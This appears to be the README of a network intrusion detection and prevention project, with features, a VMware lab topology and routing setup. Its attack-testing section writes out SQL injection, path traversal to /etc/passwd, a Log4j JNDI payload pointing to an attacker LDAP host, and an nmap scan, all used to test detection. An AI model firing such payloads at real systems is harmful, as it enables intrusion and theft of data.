# Cybersecurity-Projects
# CyberShield — Network Intrusion Detection & Prevention System (IDS/IPS)

CyberShield is a Network Intrusion Detection & Prevention System (IDS/IPS) engine and live monitoring console. Compatible with OISF Suricata rule syntax, EVE JSON telemetry, and inline Linux NAT/bridge packet inspection.

---

## Key Features

- **Dual Operational Modes**:
  - **Passive IDS**: Zero-latency inspection and network telemetry.
  - **Inline IPS**: Active packet dropping via transparent bridging and dynamic IP quarantine.
- **Deep Protocol Inspection**: Layer 7 decoders for HTTP, DNS, TLS (with JA3 fingerprinting), SSH, and SMB (detecting DoublePulsar / EternalBlue).
- **Rule Signature Engine**: Full Suricata syntax parser with sticky buffers (`http.uri`, `http.request_body`, `tls.sni`), thresholding, and classtypes.
- **Threat Intelligence**: IP reputation matching against DShield Top Attackers, Feodo C2, and Spamhaus DROP lists.
- **File Carving & Hashing**: TCP stream reassembly with on-the-fly MD5 and SHA-256 calculation.
- **Enterprise Logging**: Standard OISF `eve.json` and `fast.log` output with automatic log rotation.
- **SOC Operations Console**: Dark-themed management console with live incident triage, quarantine management, and geographical threat mapping.

---

## Quick Start

### 1. Installation
Copy this folder to your target Linux machine (e.g., `/opt/cybershield` or your local directory) and navigate into it:
```bash
cd cybershield
```

Install dependencies:
```bash
pip install -r requirements.txt
```

Verify installation:
```bash
python -m pytest tests -v
```

---

### 2. Launching the SOC Console
Run on your local machine:
```bash
python main.py
```
Open your browser to: **`http://localhost:8501`** (or `http://127.0.0.1:8501`).

---

## CLI Command Reference

| Command | Description |
| :--- | :--- |
| `python main.py` | Launches the CyberShield Web Console on `127.0.0.1:8501` |
| `python main.py rules` | Validates and lists loaded Suricata signatures |
| `python main.py bridge --inbound eth0 --outbound eth1` | Starts live headless inline bridge |
| `sudo bash start.sh` | Configures Linux NICs/NAT and launches the web console |
| `sudo bash start.sh --reset` | Flushes stale iptables/logs and launches cleanly |

---

## Network Lab & Virtual Machine Setup Guide

This guide details the complete deployment topology for evaluating inline intrusion detection and prevention across multiple virtual machines (e.g. VMware Workstation).

### 1. Lab Architecture Overview

```
+------------------------------------+          +-------------------------------------------------+          +------------------------------------+
|         Attacker / WAN Link        |          |            CyberShield Gateway (Kali / Linux)   |          |         Protected Secure LAN       |
|  - OS: Windows Host / Linux        |  Inbound |  - Inbound NIC (eth0):  VMnet0 / VMnet1 (WAN)   | Outbound |  - OS: Windows 11 (serverpc)       |
|  - Role: Generates external traffic| (WAN)    |  - Outbound NIC (eth1): VMnet2 (Protected LAN)  | (LAN)    |  - IP: 192.168.20.101 / 24         |
|    and security exploits           +--------->|  - Inspection: Deep Packet Inspection & IPS     +--------->|  - Gateway: 192.168.20.1 (Kali)    |
|                                    |          |  - NAT Routing: Masquerades clean LAN traffic   |          |  - DNS: 8.8.8.8                    |
+------------------------------------+          +------------------------+------------------------+          +------------------------------------+
                                                                         |
                                                            [Malicious Packets Dropped]
                                                            [Attacker IPs Quarantined]
```

---

### 2. VMware Virtual Switch Configuration

In VMware Workstation, open **Edit > Virtual Network Editor** (run with Administrator privileges):

| Virtual Network | Type | Subnet | Description |
| :--- | :--- | :--- | :--- |
| **`VMnet0`** or **`VMnet1`** | Bridged / Host-Only | `192.168.1.0/24` or `192.168.10.0/24` | **Inbound WAN**: Receives incoming external traffic and attacks. |
| **`VMnet2`** | Custom / Host-Only | `192.168.20.0/24` | **Outbound Protected LAN**: Isolated private segment for internal target assets. |
| **`VMnet8`** | NAT | `192.168.236.0/24` | **Management**: Dedicated adapter for gateway updates, SSH, and internet. |

---

### 3. Virtual Machine Adapter Assignments

- **Gateway Machine (Debian / Kali running CyberShield)**:
  - Network Adapter 1: `VMnet0` (Bridged to physical Wi-Fi/NIC) or `VMnet1` (Inbound WAN)
  - Network Adapter 2: `VMnet2` (Outbound Protected LAN)
  - Network Adapter 3: `NAT` (Optional management interface)
- **Protected LAN Target (Windows 11 VM)**:
  - Network Adapter 1: `VMnet2` (Private LAN only)

---

### 4. IP Addressing & Routing Configuration

#### On CyberShield Gateway (Kali Linux):
```bash
# 1. Assign Static Gateway IP on eth1 (Protected LAN)
sudo ip addr add 192.168.20.1/24 dev eth1
sudo ip link set eth1 up

# 2. Enable Kernel IP Routing
sudo sysctl -w net.ipv4.ip_forward=1
sudo iptables -P FORWARD ACCEPT

# 3. Enable Universal NAT Masquerading for Protected LAN Subnet
sudo iptables -t nat -F POSTROUTING
sudo iptables -t nat -A POSTROUTING -s 192.168.20.0/24 -j MASQUERADE
```

#### On Protected LAN Client (Windows 11 Target):
Configure static IPv4 inside `ncpa.cpl`:
- **IP Address**: `192.168.20.101`
- **Subnet Mask**: `255.255.255.0`
- **Default Gateway**: `192.168.20.1` (Points to Kali `eth1`)
- **DNS Server**: `8.8.8.8`

---

### 5. Starting the Inline IPS Bridge

From your terminal on the Gateway machine:
```bash
sudo python3 main.py
```
Open the browser at `http://127.0.0.1:8501`:
1. Select **IPS Mode** under *1. Engine Mode*.
2. Inbound Interface: Select **`eth0`**.
3. Outbound Interface: Select **`eth1`**.
4. Click **Start Inline Bridge**.

---

### 6. Verification & Attack Testing Scenarios

#### A. Verify Benign (Clean) Traffic Pass-Through:
From **Windows 11 (`serverpc`)**, ping external internet or browse websites:
```cmd
ping 8.8.8.8
```
Observe the **Clean Packets Forwarded** metric on the dashboard incrementing without any false alerts.

#### B. Execute Attack Scenarios from WAN (Host or Attacker):
From your external attacker terminal, fire test exploits directed at the Gateway WAN IP:

```bash
# 1. SQL Injection Probe
curl "http://192.168.1.87/?id=1' UNION SELECT username,password FROM users--"

# 2. Path Traversal (LFI) Probe
curl "http://192.168.1.87/index.php?file=../../../../etc/passwd"

# 3. Apache Log4j JNDI RCE Exploit Probe
curl -H "User-Agent: \${jndi:ldap://192.168.1.70:1389/Exploit}" "http://192.168.1.87/"

# 4. Port Reconnaissance Scan
nmap -sS -p 21,22,80,443,445 192.168.1.87
```

**Expected Result**:
- Packets are deep-inspected, flagged against active signatures, and dropped inline before reaching the private LAN.
- Attacker IP is dynamically placed in the **Active Quarantine Table** with a real-time countdown timer, actively blocked at the firewall.

---

## Deploying Inline IPS in a Linux / Kali VM

To prepare bridge interfaces (`eth0`/`eth1`), ensure LAN NAT forwarding (`192.168.20.0/24`), and launch CyberShield:
```bash
sudo bash start.sh
```

To flush stale `iptables` quarantines, clear previous logs, and restart cleanly:
```bash
sudo bash start.sh --reset
```

---

## Project Structure

```
cybershield/
├── app.py                      # CyberShield Web Console (Streamlit)
├── main.py                     # Unified CLI orchestration tool
├── start.sh                    # Linux launcher, NIC/NAT setup, & --reset helper
├── requirements.txt            # Python package requirements
├── config/
│   ├── suricata.yaml           # Core engine & AF_PACKET bridge configuration
│   └── ip_reputation.yaml      # Threat intelligence reputation lists & GeoIP
├── core/
│   ├── __init__.py
│   ├── engine.py               # Main packet processing pipeline & bridge
│   ├── rule_parser.py          # Suricata-compatible rule parser & sticky buffers
│   ├── protocol_parser.py      # L7 parsers (HTTP, DNS, TLS, SSH, SMB) & JA3/JA4
│   ├── anomaly_detector.py     # Stateful ARP/DNS spoofing, floods, & scan detection
│   ├── ips_blocker.py          # Inline drop, L2 MAC block, & iptables/NAT guard
│   ├── file_extractor.py       # Stream file carving & SHA-256 hashing
│   ├── reputation.py           # Threat intel IP scoring & GeoIP resolution
│   ├── eve_logger.py           # OISF EVE JSON & fast.log generator (auto-rotated)
│   └── pdf_report.py           # Executive PDF audit report builder
├── data/
│   ├── eve.json                # Structured JSON event stream
│   └── fast.log                # Compact alert & drop log
├── rules/
│   ├── attack_prevention.rules # Curated exploit & attack signatures
│   ├── emerging-threats.rules  # ET Open signatures
│   └── local.rules             # Custom enterprise policy rules
└── tests/
    └── test_engine.py          # Pytest verification test suite
```
